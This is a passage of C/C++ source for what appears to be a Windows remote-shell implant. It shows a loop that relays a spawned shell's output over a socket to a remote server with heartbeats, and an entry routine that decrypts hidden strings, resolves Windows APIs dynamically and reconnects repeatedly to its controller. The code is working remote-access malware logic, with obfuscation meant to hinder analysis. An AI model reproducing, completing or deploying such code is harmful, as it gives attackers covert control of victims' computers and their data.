            if (!g_api.PeekNamedPipe(out_r, 0, 0, 0, &avail, 0)) break;
            if (!avail) break;
            u32 want = avail > sizeof out_buf ? (u32)sizeof out_buf : avail;
            u32 got = 0;
            if (!g_api.ReadFile(out_r, out_buf, want, &got, 0) || got == 0) break;
            if (!send_frame(s, FT_DATA, out_buf, got)) { over = 1; break; }
        }
        if (over) break;

        u32 code = 0;
        if (g_api.GetExitCodeProcess(pi.hProcess, &code) && code != STILL_ACTIVE) {
            log_line("shell exited", 0);
            over = 1;
            break;
        }

        u32 now = g_api.GetTickCount();
        if (now - last_hb >= g_hb_ms) {
            if (!send_frame(s, FT_HB, 0, 0)) { over = 1; break; }
            last_hb = now;
        }
    }

    cleanup_child(&pi, in_w, out_r);
    return 0;
}

// ------------------------------------------------------------------------
// Entry
// ------------------------------------------------------------------------
extern "C" void __attribute__((noreturn)) t18_entry(void)
{
    decrypt_strings();

    if (!resolve_apis()) {
        // No CRT, no ExitProcess yet: crash deterministically.
        for (;;) __asm__ volatile("int3");
    }

    if (!load_config()) g_api.ExitProcess(3);
    parse_cli();
    build_paths();
    log_open();
    log_line("agent start", 0);

    for (;;) {
        uintptr_t s = net_connect();
        if (s == INVALID_SOCKET) {
            log_line("connect failed", 0);
            if (!sleep_kill_aware(reconnect_delay())) {
                log_line("kill switch (backoff)", 0);
                g_api.ExitProcess(0);
            }
            continue;
        }
        log_line("connect ok", 0);
        if (!send_info(s)) {
            g_api.closesocket(s);
            if (!sleep_kill_aware(reconnect_delay())) g_api.ExitProcess(0);
            continue;
        }
        int r = run_session(s);
        g_api.closesocket(s);
        if (r == 1) g_api.ExitProcess(0);
        log_line("session end", 0);
        if (!sleep_kill_aware(reconnect_delay())) {
            log_line("kill switch (backoff)", 0);
            g_api.ExitProcess(0);
        }
    }
}
